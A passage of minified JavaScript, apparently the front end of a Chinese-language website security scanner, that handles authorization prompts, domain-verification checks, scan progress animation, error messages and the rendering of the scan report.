Date().toISOString();localStorage.setItem("vs_auth_checked_at",d),pe("/api/scan-auth-log",{method:"POST",body:JSON.stringify({authorized_at:d})}).catch(function(){})}catch{}let r=document.getElementById("scan-url-confirmed"),s=r?r.value.trim():"";if(!s){let d=document.getElementById("scan-url");s=d?d.value.trim():"",s&&r&&(r.value=s)}if(!s){ke=!1,fe("scan-btn",!1),I("请输入有效网址");return}/^https?:\/\//i.test(s)||(s="https://"+s);try{let p=new URL(s).hostname.toLowerCase();if(!p){ke=!1,fe("scan-btn",!1),I("网址格式不正确，请输入完整域名（如 example.com）");return}let h=/^(\d{1,3}\.){3}\d{1,3}$/.test(p)||p.indexOf(":")>=0,m=p==="localhost",f=p.indexOf(".")>=0;if(!h&&!m&&!f){ke=!1,fe("scan-btn",!1),I("网址格式不正确，请输入完整域名（如 example.com）或 IP 地址");return}}catch{ke=!1,fe("scan-btn",!1),I("网址格式不正确，请输入有效的 URL");return}let a=ut(s);Be("result");let o='<div class="report-header fade-in-up"><div style="font-size:48px;margin-bottom:16px"></div><h2 style="margin-bottom:8px;font-size:clamp(16px,5vw,22px)">正在扫描 '+w(a)+`</h2><p style="color:var(--text-lighter);font-size:13px;margin-bottom:20px">安全扫描引擎正在执行目标扫描...</p><div style="max-width:min(320px,90vw);margin:0 auto 20px;background:rgba(255,255,255,0.1);border-radius:2px;height:8px;overflow:hidden"><div id="scan-progress-bar" style="height:100%;background:linear-gradient(90deg,#4b6eaf,#818cf8);width:5%;border-radius:2px;transition:width 0.3s"></div></div><div id="scan-progress-text" style="font-size:12px;color:var(--text-lighter)">正在初始化扫描引擎...</div><button onclick="cancelScan()" style="margin-top:20px;padding:10px 24px;background:rgba(199,84,80,0.15);color:#c75450;border:1px solid rgba(199,84,80,0.3);border-radius:2px;cursor:pointer;font-size:13px;font-weight:500;transition:background 0.15s" onmouseover="this.style.background='rgba(199,84,80,0.25)'" onmouseout="this.style.background='rgba(199,84,80,0.15)'"> 取消扫描</button></div>`,n=document.getElementById("result-content");n&&(n.innerHTML=o);let l=document.querySelector('input[name="scan-depth"]:checked'),v=(l&&l.value||"standard")==="deep";sr(s,a,v,i)}catch(e){console.error("startScan error:",e),ke=!1,fe("scan-btn",!1),fe("scan-btn-step1",!1);let t=document.getElementById("result-content");t?t.innerHTML='<div class="card" style="text-align:center;padding:40px 20px"><div style="font-size:48px;margin-bottom:12px">错误：</div><h3 style="color:var(--danger);margin-bottom:8px">启动失败</h3><p style="color:var(--text-secondary);font-size:13px;margin-bottom:16px">页面在启动扫描时遇到问题。</p><p style="color:var(--text-lighter);font-size:12px;margin-bottom:16px">错误信息：'+w(e.message||String(e))+`</p><button class="btn btn-primary" onclick="navigateTo('home')"> 返回首页</button></div>`:I("启动失败："+(e.message||String(e)),"error")}}function Pa(){ke&&(Pe=!0,ke=!1,fe("scan-btn",!1),typeof Ze=="function"&&Ze(),typeof Oi=="function"&&Oi(),I("扫描已取消"),setTimeout(function(){Be("home"),Pe=!1},300))}function sr(e,t,i,r){ar();let a=setTimeout(function(){Pe||(Ze(),setTimeout(function(){Pe||(Bt("扫描超时，目标网站可能响应缓慢或无法访问。请检查网址是否正确，或稍后重试。",e),ke=!1,fe("scan-btn",!1),fe("scan-btn-step1",!1),fe("scan-btn-step1",!1))},600))},i?12e4:6e4);pe("/api/scan",{method:"POST",body:JSON.stringify({url:e,depth:i?"deep":"standard",authorized:!!r})}).then(function(o){if(!Pe)return clearTimeout(a),o.json().then(function(n){return n._status=o.status,n}).catch(function(){throw new Error("服务器返回异常（HTTP "+o.status+"），请稍后重试")})}).then(function(o){if(!Pe){if(clearTimeout(a),gi(o)){Ze(),setTimeout(function(){if(Pe)return;I(ai(o),"error");let n=document.getElementById("result-content");n&&(n.innerHTML='<div class="card" style="text-align:center;padding:36px 20px"><div style="font-size:44px;margin-bottom:12px">额度不足</div><h3 style="margin:0 0 8px;color:var(--warning)">当前额度不够继续扫描</h3><p style="color:var(--text-secondary);font-size:13px;line-height:1.7;margin:0 0 16px">'+w(ai(o))+`</p><button class="btn btn-primary" onclick="navigateTo('billing')">去充值</button> <button class="btn btn-secondary" onclick="navigateTo('profile')">查看额度</button></div>`),Ne(),ke=!1,fe("scan-btn",!1)},600);return}if(o._status&&o._status>=400){Ze(),setTimeout(function(){if(Pe)return;let n=Je(o);o._status===403?n=n+`

如需扫描自有域名，请先完成域名归属验证；如果只是体验功能，请改用 example.com、httpbin.org 等公开演示站点。`:o._status===429&&(n="扫描请求过于频繁，请等待 1 分钟后重试。"),Bt(n,e),ke=!1,fe("scan-btn",!1)},600);return}if(o.error){Ze(),setTimeout(function(){Pe||(Bt(Je(o),e),ke=!1,fe("scan-btn",!1))},600);return}Ze(),setTimeout(function(){if(Pe)return;let n=Fa(e,o);ce=n,ur(),Ht(n),ke=!1,fe("scan-btn",!1),fe("scan-btn-step1",!1),Ne()},400)}}).catch(function(o){Pe||(clearTimeout(a),Ze(),setTimeout(function(){if(Pe)return;let n=kt(o)||"扫描服务连接失败，请检查网络或稍后重试";Bt(n,e),ke=!1,fe("scan-btn",!1),fe("scan-btn-step1",!1)},600))})}function Fa(e,t){let i=ut(e);t=t||{};let r=Array.isArray(t.findings)?t.findings:[];r.forEach(function(n){if(n.severity&&!n.level_zh){let l={high:"高风险",medium:"中风险",low:"低风险",critical:"严重"};n.level_zh=l[n.severity]||"低风险",n.level=n.level_zh}});let s=t.score,a=t.risk_level,o={summary:"对 "+i+" 的真实安全扫描已完成。共发现 "+r.length+" 个安全问题，综合安全评分为 "+s+" 分（满分 100）。",priority:r.length>0?'优先修复标记为"高风险"的安全问题。':"安全状况良好，建议持续监控。",boundary:"本次检测基于真实 HTTP 响应头判断。"};return{url:e,time:new Date().toLocaleString("zh-CN"),score:s,risk_level:a,scan_mode:"real",scan_id:t.scan_id||null,ai_report:o,owasp_coverage:t.owasp_coverage||[],findings:r,header_details:t.header_details||[],info_leaks:t.info_leaks||[],cors:t.cors||null,cookie_issues:t.cookie_issues||[],raw_headers:t.raw_headers||{},is_https:t.is_https!==!1,restricted:t.restricted||!1,restricted_reason:t.restricted_reason||"",restricted_code:t.restricted_code||"",redirected:t.redirected||!1,redirect_reason:t.redirect_reason||"",headers:t.headers||t.raw_headers||{},waf:t.waf||(t.waf_list&&t.waf_list[0]?t.waf_list[0].name:null),ssl:t.ssl||t.ssl_info||{},duration_ms:t.duration_ms||0,report_share_id:t.report_share_id||null,discovered_at:r.length>0&&r[0].discovered_at?r[0].discovered_at:new Date().toISOString()}}function Bt(e,t){let i=document.getElementById("result-content");if(!i){setTimeout(function(){Bt(e,t)},0);return}let r=w(t),s=/login|redirect|spm|havana|sso|auth|signin/i.test(t),a=t.length>80,o="";try{let h=new URL(t);o=h.protocol+"//"+h.hostname}catch{}let n=e&&(e.indexOf("无法解析")!==-1||e.indexOf("DNS")!==-1);if(e&&e.indexOf("超时"),e&&e.indexOf("无法连接"),e&&(e.indexOf("域名归属验证")!==-1||e.indexOf("域名验证")!==-1)){let h='<div class="card" style="padding:24px;background:rgba(59,130,246,0.08);border:1px solid rgba(59,130,246,0.3);border-radius:2px;text-align:center;max-width:600px;margin:0 auto;">';h+='<div style="font-size:14px;font-weight:600;color:#4b6eaf;margin-bottom:12px">安全登录</div>',h+='<h3 style="margin:0 0 8px;color:#4b6eaf">深度扫描需要域名归属验证</h3>',h+='<p style="color:var(--text-secondary);margin:0 0 20px;font-size:14px;line-height:1.6">'+w(e)+"</p>",h+='<p style="color:var(--text-secondary);margin:0 0 20px;font-size:13px">为了符合安全要求，深度扫描（爬虫 + 漏洞探测）需要先证明您拥有该域名。</p>',h+='<div style="display:flex;gap:12px;justify-content:center;flex-wrap:wrap">',h+=`<button onclick="document.getElementById('scan-url').value='`+r+`'; goVerifyStep2();" class="btn-primary" style="padding:10px 20px;border-radius:2px;border:none;background:#4b6eaf;color:white;cursor:pointer;font-size:14px">立即验证域名</button>`,h+=`<button onclick="startScanDirect('`+r+`', false)" class="btn-secondary" style="padding:10px 20px;border-radius:2px;border:1px solid var(--border);background:transparent;color:var(--text-primary);cursor:pointer;font-size:14px">改用普通扫描</button>`,h+="</div></div>",i.innerHTML=h;return}let u="扫描未完成",v=e,d=["&#x2022; 目标站点可能拒绝自动化请求（反爬机制）","&#x2022; 目标需要登录或身份认证","&#x2022; 当前 URL 是跳转/登录链接，不是主站","&#x2022; 网站设置了访问限制（如 IP 黑名单）","&#x2022; 网站已下线或服务器故障"];n&&(u="域名无法解析",d=["&#x2022; 网址拼写错误，或域名尚未注册","&#x2022; DNS 服务器暂时无法解析","&#x2022; 本地网络 DNS 配置问题"]);let p='<div class="report-header fade-in-up">';p+='<div style="margin-bottom:12px">',p+='<span style="display:inline-flex;align-items:center;gap:4px;background:rgba(199,84,80,0.15);color:#c75450;border:1px solid rgba(199,84,80,0.3);border-radius:2px;padding:4px 12px;font-size:12px;font-weight:700">扫描未完成</span>',p+="</div>",p+='<div class="score-ring-wrap">',p+='<div class="score-ring" style="background:#3c3f41">',p+='<div class="score-value" style="color:#fff">--</div>',p+='<div class="score-label" style="color:rgba(255,255,255,0.7)">无法评分</div>',p+="</div></div>",p+='<div class="report-url">'+r+"</div>",p+='<div class="report-time">'+new Date().toLocaleString("zh-CN")+"</div>",p+='<span class="risk-badge high">未完成</span>',p+="</div>",p+='<div class="card fade-in-up" style="animation-delay:0.1s;text-align:center;padding:40px 20px">',p+='<div style="font-size:48px;margin-bottom:16px"></div>',p+='<h3 style="margin-bottom:12px;color:var(--danger)">'+u+"</h3>",p+='<p style="color:var(--text-light);margin-bottom:20px;max-width:400px;margin-left:auto;margin-right:auto">'+w(v)+"</p>",(s||a)&&(p+='<div style="background:rgba(240,167,50,0.1);border:1px solid rgba(240,167,50,0.3);border-radius:var(--radius-sm);padding:16px;text-align:left;font-size:13px;color:var(--text-secondary);line-height:2;margin-bottom:16px">',p+="<p><strong>提示： 检测到登录/跳转长链接</strong></p>",p+="<p>建议扫描网站主域名，而不是登录页或跳转链接。</p>",o&&(p+='<div style="margin-top:10px;text-align:center">',p+=`<button class="btn btn-primary" onclick="retryScanWithUrl('`+w(o)+`')" style="font-size:13px"> 改扫主域名：`+w(o)+"</button>",p+="</div>"),p+="</div>"),p+='<div style="background:var(--bg);border-radius:var(--radius-sm);padding:16px;text-align:left;font-size:13px;color:var(--text-secondary);line-height:2">',p+="<p><strong>可能的原因：</strong></p>",d.forEach(function(h){p+="<p>"+h+"</p>"}),p+="</div>",p+='<div style="margin-top:20px;text-align:left;border-top:1px solid var(--border);padding-top:20px">',p+='<label style="font-size:13px;font-weight:600;display:block;margin-bottom:6px">修改网址重新扫描：</label>',p+='<div style="display:flex;gap:8px">',p+='<input id="retry-url-input" type="url" value="'+r+'" style="flex:1;padding:10px 14px;border:2px solid var(--border);border-radius:2px;font-size:14px;outline:none" />',p+='<button class="btn btn-primary" onclick="retryScan()" style="white-space:nowrap"> 重试</button>',p+="</div>",p+='<div style="margin-top:12px;text-align:center">',p+='<button onclick="backToScanInput()" style="background:none;border:none;color:var(--primary);font-size:13px;cursor:pointer"><- 返回修改网址</button>',p+="</div></div>",p+="</div>",i.innerHTML=p,Be("result")}function ja(e){ke=!1,fe("scan-btn",!1);let t=document.getElementById("scan-url");t&&(t.value=e),Ji()}function Ha(){ke=!1,fe("scan-btn",!1);let e=document.getElementById("verify-step-1"),t=document.getElementById("verify-step-2"),i=document.getElementById("verify-step-3");e&&(e.style.display="block"),t&&(t.style.display="none"),i&&(i.style.display="none");let r=document.getElementById("result-content");r&&(r.innerHTML=""),Be("scan")}function $a(){ke=!1,fe("scan-btn",!1);let e=document.getElementById("retry-url-input");if(!e)return;let t=e.value.trim();if(!t){I("请输入有效网址");return}let i=document.getElementById("auth-check");if(!i||!i.checked){I("请确认你拥有该域名或已获得授权。未经授权的安全扫描可能违反法律法规。");return}/^https?:\/\//i.test(t)||(t="https://"+t),e.value=t;let r=ut(t),s=document.getElementById("result-content");if(!s)return;let o=[{id:"dns",label:"DNS 解析",detail:r},{id:"connect",label:"TCP 连接",detail:"443/80 端口"},{id:"headers",label:"响应头判断",detail:"9 项安全头"},{id:"ssl",label:"SSL 证书检查",detail:"证书链/有效期"},{id:"sensitive",label:"敏感路径扫描",detail:"12 个路径"},{id:"waf",label:"WAF 识别",detail:"6 类厂商指纹"},{id:"report",label:"报告",detail:"评分/建议"}].map(function(v,d){return'<div id="stage-'+v.id+'" class="scan-stage" style="display:flex;align-items:center;gap:10px;padding:10px 12px;background:rgba(255,255,255,0.04);border:1px solid rgba(255,255,255,0.06);border-radius:2px;margin-bottom:6px;opacity:0.4;transition:all 0.3s"><div class="stage-icon" style="width:24px;height:24px;border-radius:50%;background:rgba(75,110,175,0.15);display:flex;align-items:center;justify-content:center;font-size:12px;color:#a5b4fc">...</div><div style="flex:1"><div style="font-size:13px;font-weight:600">'+v.label+'</div><div style="font-size:11px;color:var(--text-secondary)">'+v.detail+'</div></div><div class="stage-status" style="font-size:11px;color:var(--text-secondary)">等待</div></div>'}).join(""),n='<div class="report-header fade-in-up"><div style="position:relative;height:160px;margin-bottom:16px;display:flex;align-items:center;justify-content:center"><div id="scan-3d-orbit" style="position:relative;width:140px;height:140px"><div style="position:absolute;inset:0;border-radius:50%;border:2px solid rgba(75,110,175,0.3);animation:spin 3s linear infinite"></div><div style="position:absolute;inset:14px;border-radius:50%;border:2px solid rgba(168,85,247,0.4);animation:spin 2s linear infinite reverse"></div><div style="position:absolute;inset:28px;border-radius:50%;border:2px solid rgba(115,201,144,0.3);animation:spin 4s linear infinite"></div><div style="position:absolute;inset:0;border-radius:50%;border:2px solid rgba(75,110,175,0.4);animation:pulse-ring 2s ease-out infinite"></div><div style="position:absolute;inset:0;border-radius:50%;border:2px solid rgba(168,85,247,0.3);animation:pulse-ring 2s ease-out infinite 0.6s"></div><div id="scan-3d-core" style="position:absolute;inset:42px;border-radius:50%;background:radial-gradient(circle,rgba(75,110,175,0.7),rgba(75,110,175,0.15));display:flex;flex-direction:column;align-items:center;justify-content:center;color:#fff;box-shadow:0 0 30px rgba(75,110,175,0.5)"><span id="scan-percent" style="font-size:26px;font-weight:800;line-height:1">0%</span><span style="font-size:9px;opacity:0.8;margin-top:2px">扫描中</span></div></div></div><div style="max-width:min(420px,calc(100% - 32px));margin:0 auto 16px"><div style="height:6px;background:rgba(255,255,255,0.1);border-radius:3px;overflow:hidden"><div id="scan-main-progress" style="height:100%;width:0%;background:#3c3f41;border-radius:3px;transition:width 0.5s ease;box-shadow:0 0 10px rgba(75,110,175,0.5)"></div></div></div><div id="scan-live-text" style="height:20px;font-size:12px;color:#a5b4fc;margin-bottom:14px;text-align:center;overflow:hidden;transition:all 0.3s"><span style="display:inline-block;animation:scan-text-glow 1.5s ease-in-out infinite">正在初始化扫描引擎...</span></div><h2 style="margin-bottom:6px;font-size:clamp(16px,5vw,20px)">正在扫描 '+w(r)+'</h2><p style="color:var(--text-lighter);font-size:12px;margin-bottom:18px">安全扫描引擎 · 7 阶段实时扫描中</p><div style="max-width:min(420px,calc(100% - 32px));margin:0 auto;text-align:left">'+o+`</div><button onclick="cancelScan()" style="margin-top:20px;padding:10px 24px;background:rgba(199,84,80,0.15);color:#c75450;border:1px solid rgba(199,84,80,0.3);border-radius:2px;cursor:pointer;font-size:13px;font-weight:600;transition:all 0.2s" onmouseover="this.style.background='rgba(199,84,80,0.25)'" onmouseout="this.style.background='rgba(199,84,80,0.15)'"> 取消扫描</button></div><style>@keyframes spin{from{transform:rotate(0)}to{transform:rotate(360deg)}}@keyframes pulse-ring{0%,100%{transform:scale(1);opacity:1}}@keyframes scan-text-glow{0%,100%{opacity:1}}</style>`;s.innerHTML=n,or();let u=((document.querySelector('input[name="scan-depth"]:checked')||{}).value||"standard")==="deep";sr(t,r,u)}function pi(e,t){let i=document.getElementById("stage-"+e);if(!i)return;i.style.opacity="1";let r=i.querySelector(".stage-icon"),s=i.querySelector(".stage-status");t==="running"?(i.style.background="rgba(75,110,175,0.12)",i.style.borderColor="rgba(75,110,175,0.4)",r.style.background="rgba(75,110,175,0.4)",r.style.color="#fff",r.innerHTML="刷新",r.style.animation="spin 1s linear infinite",s.innerHTML='<span style="color:#a5b4fc">扫描中</span>'):t==="done"?(i.style.background="rgba(115,201,144,0.1)",i.style.borderColor="rgba(115,201,144,0.3)",r.style.background="rgba(115,201,144,0.3)",r.style.color="#73c990",r.style.animation="none",r.innerHTML="",s.innerHTML='<span style="color:#73c990">完成</span>'):t==="fail"&&(i.style.background="rgba(199,84,80,0.1)",i.style.borderColor="rgba(199,84,80,0.3)",r.style.background="rgba(199,84,80,0.3)",r.style.color="#c75450",r.style.animation="none",r.innerHTML="",s.innerHTML='<span style="color:#c75450">失败</span>')}function ar(){let e=["dns","connect","headers","ssl","sensitive","waf","report"],t=0;We&&(clearInterval(We),We=null);function i(){t>0&&t<=e.length&&pi(e[t-1],"done"),t<e.length?(pi(e[t],"running"),t++):(clearInterval(We),We=null)}i(),We=setInterval(i,700)}function Ze(){We&&(clearInterval(We),We=null),["dns","connect","headers","ssl","sensitive","waf","report"].forEach(function(t){pi(t,"done")}),lr(100,"扫描完成，报告...")}function or(){Re=0,Vt=0,De&&(clearInterval(De),De=null),Fe&&(Fe.forEach(function(t){clearTimeout(t)}),Fe=[]);let e=0;De=setInterval(function(){Re<30?e+=Math.random()*5+2:Re<60?e+=Math.random()*3+1:Re<85?e+=Math.random()*2+.5:e+=Math.random()*.8+.2,e=Math.min(e,95),Re<e&&(Re+=(e-Re)*.3,Re=Math.min(Re,95));let t=document.getElementById("scan-main-progress"),i=document.getElementById("scan-percent");if(t&&(t.style.width=Math.round(Re)+"%"),i&&(i.textContent=Math.round(Re)+"%"),Math.random()<.15&&Vt<hn.length-1){Vt++;let r=document.getElementById("scan-live-text");if(r){r.style.opacity="0";let s=setTimeout(function(){if(!De)return;let a=r.querySelector("span");a&&(a.textContent=hn[Vt]),r.style.opacity="1"},200);Fe||(Fe=[]),Fe.push(s)}}},200)}function Oi(){De&&(clearInterval(De),De=null),Fe&&(Fe.forEach(function(e){clearTimeout(e)}),Fe=[])}function lr(e,t){Re=e;let i=document.getElementById("scan-main-progress"),r=document.getElementById("scan-percent");if(i&&(i.style.width=e+"%"),r&&(r.textContent=Math.round(e)+"%"),t){let s=document.getElementById("scan-live-text");if(s){let a=s.querySelector("span");a&&(a.textContent=t)}}e>=100&&(De&&(clearInterval(De),De=null),Fe&&(Fe.forEach(function(s){clearTimeout(s)}),Fe=[]))}function dr(e){let t=[{name:"安全响应头",score:0},{name:"SSL/TLS",score:0},{name:"敏感文件",score:0},{name:"WAF 防护",score:0},{name:"漏洞检测",score:0}],i=e.findings||[];i.forEach(function(d){let p=(d.name||"").toLowerCase(),h=(d.owasp||"").toLowerCase();(p.indexOf("安全响应头")>=0||p.indexOf("响应头")>=0||h.indexOf("a05")>=0)&&(t[0].score=Math.max(t[0].score,d.level==="高风险"?30:d.level==="中风险"?60:80)),(p.indexOf("https")>=0||p.indexOf("ssl")>=0||p.indexOf("tls")>=0||p.indexOf("证书")>=0)&&(t[1].score=Math.max(t[1].score,d.level==="高风险"?30:d.level==="中风险"?60:80)),(p.indexOf("敏感文件")>=0||p.indexOf(".env")>=0||p.indexOf(".git")>=0||p.indexOf("暴露")>=0)&&(t[2].score=Math.max(t[2].score,d.level==="高风险"?30:d.level==="中风险"?60:80)),(p.indexOf("waf")>=0||p.indexOf("防火墙")>=0)&&(t[3].score=Math.max(t[3].score,d.level==="高风险"?30:d.level==="中风险"?60:80)),(p.indexOf("注入")>=0||p.indexOf("xss")>=0||p.indexOf("sql")>=0||p.indexOf("csrf")>=0)&&(t[4].score=Math.max(t[4].score,d.level==="高风险"?30:d.level==="中风险"?60:80))});let r=i.length>0;t.forEach(function(d){d.score===0&&(d.score=r?85:95)});let s=150,a=150,o=110,n=t.length,l=[],u='<svg viewBox="0 0 300 300" style="max-width:300px;margin:0 auto;display:block" aria-label="安全维度">';for(let d=1;d<=5;d++){let p=o*d/5,h=[];for(let m=0;m<n;m++){let f=-Math.PI/2+m*2*Math.PI/n;h.push((s+p*Math.cos(f)).toFixed(1)+","+(a+p*Math.sin(f)).toFixed(1))}u+='<polygon points="'+h.join(" ")+'" fill="none" stroke="rgba(75,110,175,0.15)" stroke-width="1"/>'}for(let d=0;d<n;d++){let p=-Math.PI/2+d*2*Math.PI/n;u+='<line x1="'+s+'" y1="'+a+'" x2="'+(s+o*Math.cos(p)).toFixed(1)+'" y2="'+(a+o*Math.sin(p)).toFixed(1)+'" stroke="rgba(75,110,175,0.2)" stroke-width="1"/>'}let v=[];for(let d=0;d<n;d++){let p=-Math.PI/2+d*2*Math.PI/n,h=o*t[d].score/100;v.push((s+h*Math.cos(p)).toFixed(1)+","+(a+h*Math.sin(p)).toFixed(1)),l.push({x:s+h*Math.cos(p),y:a+h*Math.sin(p),name:t[d].name,score:t[d].score})}return u+='<polygon points="'+v.join(" ")+'" fill="rgba(75,110,175,0.35)" stroke="#4b6eaf" stroke-width="2"/>',l.forEach(function(d){u+='<circle cx="'+d.x.toFixed(1)+'" cy="'+d.y.toFixed(1)+'" r="4" fill="#4b6eaf" stroke="#bbbbbb" stroke-width="1.5"/>'}),l.forEach(function(d,p){let h=-Math.PI/2+p*2*Math.PI/n,m=s+(o+22)*Math.cos(h),f=a+(o+22)*Math.sin(h),y=m<s-5?"end":m>s+5?"start":"middle";u+='<text x="'+m.toFixed(1)+'" y="'+f.toFixed(1)+'" text-anchor="'+y+'" dominant-baseline="middle" font-size="11" font-weight="600" fill="currentColor">'+w(d.name)+" "+d.score+"</text>"}),u+="</svg>",u}function Ht(e){try{if(_s(e)){Hs(),Be("result"),Un(e),ce=e,ur(e);return}e=e||{},e.findings=Array.isArray(e.findings)?e.findings:[],e.owasp_coverage=Array.isArray(e.owasp_coverage)?e.owasp_coverage:[],e.header_details=Array.isArray(e.header_details)?e.header_details:[],e.info_leaks=Array.isArray(e.info_leaks)?e.info_leaks:[],e.cookie_issues=Array.isArray(e.cookie_issues)?e.cookie_issues:[],e.waf=Array.isArray(e.waf)?e.waf:[],e.sensitive_paths=Array.isArray(e.sensitive_paths)?e.sensitive_paths:[],e.crawled_pages=Array.isArray(e.crawled_pages)?e.crawled_pages:[],e.vuln_tests=Array.isArray(e.vuln_tests)?e.vuln_tests:[],e.score_breakdown=Array.isArray(e.score_breakdown)?e.score_breakdown:[],e.owasp_coverage=Array.isArray(e.owasp_coverage)?e.owasp_coverage:[],e.ai_report=e.ai_report&&typeof e.ai_report=="object"?e.ai_report:{summary:"扫描完成",priority:"暂无优先事项"},e.score=typeof e.score=="number"?e.score:parseInt(e.score,10)||0,e.score=Math.max(0,Math.min(100,e.score)),e.raw_headers=e.raw_headers&&typeof e.raw_headers=="object"?e.raw_headers:{};let t=0,i=0,r=0;e.findings.forEach(function(c){c.level==="高风险"?t++:c.level==="中风险"?i++:r++});let s=e.score<50?"high":e.score<75?"medium":"low",a=ti(e.score),o=si(e.score),n="";n+='<div class="report-header fade-in-up">',n+='<div style="margin-bottom:12px">',e.restricted?n+='<span style="display:inline-flex;align-items:center;gap:4px;background:rgba(240,167,50,0.15);color:#f0a732;border:1px solid rgba(240,167,50,0.3);border-radius:2px;padding:4px 12px;font-size:12px;font-weight:700">受限扫描报告</span>':n+='<span style="display:inline-flex;align-items:center;gap:4px;background:rgba(115,201,144,0.15);color:#73c990;border:1px solid rgba(115,201,144,0.3);border-radius:2px;padding:4px 12px;font-size:12px;font-weight:700">真实扫描</span>',n+="</div>",e.tls_verify_skipped&&(n+='<div style="background:rgba(199,84,80,0.08);border:1px solid rgba(199,84,80,0.2);border-radius:2px;padding:12px 16px;margin-bottom:16px;text-align:left;font-size:13px;color:#c75450;line-height:1.6">',n+="<strong>诊断模式</strong><br/>",n+="当前扫描跳过了 TLS 证书验证，结果仅供诊断参考。生产环境建议开启 TLS_VERIFY=true。",n+="</div>"),e.restricted?(n+='<div style="background:rgba(240,167,50,0.08);border:1px solid rgba(240,167,50,0.2);border-radius:2px;padding:12px 16px;margin-bottom:16px;text-align:left;font-size:13px;color:#f0a732;line-height:1.6">',n+="<strong>受限扫描报告</strong><br/>",n+="目标可访问，但存在登录/WAF/反爬限制（HTTP "+(e.restricted_code||"")+"），<br/>",n+="本次扫描受到登录态、WAF 或反爬限制影响，部分结果仅供复核参考。",n+="</div>"):e.restricted_reason&&(n+='<div style="background:rgba(240,167,50,0.08);border:1px solid rgba(240,167,50,0.2);border-radius:2px;padding:12px 16px;margin-bottom:16px;text-align:left;font-size:13px;color:#f0a732;line-height:1.6">',n+="<strong>受限访问提示</strong><br/>"+w(e.restricted_reason),n+="</div>"),e.redirected&&(n+='<div style="background:rgba(59,130,246,0.08);border:1px solid rgba(59,130,246,0.2);border-radius:2px;padding:12px 16px;margin-bottom:16px;text-align:left;font-size:13px;color:#4b6eaf;line-height:1.6">',n+='<div style="display:flex;align-items:center;justify-content:space-between;flex-wrap:wrap;gap:8px">',n+="<div><strong>跳转提示</strong><br/>",n+=w(e.redirect_reason||"目标发生跳转，建议扫描最终目标地址。"),n+="</div>",n+=`<button onclick="scanRedirectTarget()" style="background:rgba(59,130,246,0.15);color:#4b6eaf;border:1px solid rgba(59,130,246,0.3);padding:6px 14px;border-radius:2px;cursor:pointer;font-size:12px;font-weight:600;white-space:nowrap;transition:background 0.15s" onmouseover="this.style.background='rgba(59,130,246,0.25)'" onmouseout="this.style.background='rgba(59,130,246,0.15)'">扫描最终地址</button>`,n+="</div></div>"),n+='<div class="score-ring-wrap score-pulse">',n+='<div class="score-ring" style="background:'+a+'">',n+='<div class="score-value" style="color:#fff">'+e.score+"</div>",n+='<div class="score-label" style="color:rgba(255,255,255,0.7)">安全评分</div>',n+="</div></div>",n+='<div class="report-url">'+w(e.url||"")+"</div>",n+='<div class="report-time">'+(e.time||"")+"</div>",n+='<span class="risk-badge '+s+'">'+(e.risk_level||"未知")+"</span>",n+="</div>";let l="";if(t+i>0?l="当前结果包含 "+t+" 个高风险和 "+i+" 个中风险项，建议先修复高风险项，再复测确认。":r>0?l="当前风险以低危和提示项为主，建议保持修复节奏并持续监控。":l="当前未发现明显风险，可作为基线结果保留，并在版本变更后复测。",n+='<div class="card fade-in-up" style="animation-delay:0.05s;padding:14px;margin-top:12px;border:1px solid rgba(75,110,175,0.25);background:rgba(60,63,65,0.9)">',n+='<div style="display:flex;align-items:center;justify-content:space-between;gap:10px;flex-wrap:wrap;margin-bottom:6px">',n+='<div style="font-size:13px;font-weight:700;color:var(--text-primary)">概览</div>',n+='<div style="font-size:12px;color:var(--text-secondary)">'+(e.restricted?"受限扫描，结论需复核":"可直接进入修复与复测")+"</div>",n+="</div>",n+='<div style="font-size:12px;color:var(--text-secondary);line-height:1.8">'+w(l)+"</div>",n+='<div style="display:flex;gap:12px;flex-wrap:wrap;margin-top:10px;font-size:12px;color:var(--text-secondary)">',n+="<span>总发现："+(e.findings.length||0)+"</span>",n+="<span>高/中风险："+t+"/"+i+"</span>",n+="<span>最近评分："+e.score+"</span>",n+="</div>",n+="</div>",n+='<div class="risk-stats fade-in-up" style="animation-delay:0.1s">',n+='<div class="risk-stat high"><div class="num">'+t+'</div><div class="label">高风险</div></div>',n+='<div class="risk-stat medium"><div class="num">'+i+'</div><div class="label">中风险</div></div>',n+='<div class="risk-stat low"><div class="num">'+r+'</div><div class="label">低风险</div></div>',n+="</div>",n+='<div class="card fade-in-up" style="animation-delay:0.15s">',n+='<div class="card-title">安全维度</div>',n+='<div id="radar-chart-container" style="display:flex;justify-content:center"></div>',n+="</div>",n+='<div class="card fade-in-up" style="animation-delay:0.2s">',n+='<div class="card-title">风险说明</div>',n+='<p style="margin:0 0 14px 0;font-size:12px;color:var(--text-secondary)">以下示例用于辅助说明常见风险的业务影响与整改必要性。</p>',n+='<div style="display:grid;grid-template-columns:repeat(3,1fr);gap:10px">',n+=`<button onclick="simulateCSRF('`+we(e.url)+`')" style="padding:10px 8px;border:1px solid rgba(199,84,80,0.3);background:rgba(199,84,80,0.08);border-radius:2px;cursor:pointer;font-size:12px;font-weight:600;color:#dc2626;transition:background 0.15s" onmouseover="this.style.background='rgba(199,84,80,0.15)'" onmouseout="this.style.background='rgba(199,84,80,0.08)'">`,n+='<div style="font-size:13px;font-weight:600;color:var(--text-primary)">CSRF</div>',n+='<div style="font-size:11px;font-weight:400;color:#7f1d1d">跨站请求伪造</div></button>',n+=`<button onclick="simulateXSS('`+we(e.url)+`')" style="padding:10px 8px;border:1px solid rgba(240,167,50,0.3);background:rgba(240,167,50,0.08);border-radius:2px;cursor:pointer;font-size:12px;font-weight:600;color:#ea580c;transition:background 0.15s" onmouseover="this.style.background='rgba(240,167,50,0.15)'" onmouseout="this.style.background='rgba(240,167,50,0.08)'">`,n+='<div style="font-size:13px;font-weight:600;color:var(--text-primary)">XSS</div>',n+='<div style="font-size:11px;font-weight:400;color:#f0a732">跨站脚本</div></button>',n+=`<button onclick="simulateClickjacking('`+we(e.url)+`')" style="padding:10px 8px;border:1px solid rgba(168,85,247,0.3);background:rgba(168,85,247,0.08);border-radius:2px;cursor:pointer;font-size:12px;font-weight:600;color:#9333ea;transition:background 0.15s" onmouseover="this.style.background='rgba(168,85,247,0.15)'" onmouseout="this.style.background='rgba(168,85,247,0.08)'">`,n+='<div style="font-size:13px;font-weight:600;color:var(--text-primary)">Clickjacking</div>',n+='<div style="font-size:11px;font-weight:400;color:#c084fc">点击劫持</div></button>',n+="</div>",n+='<div id="attack-演示-result" style="margin-top:14px"></div>',n+="</div>",e.score_breakdown&&e.score_breakdown.length>0){let c=e.score_breakdown.reduce(function(se,le){return 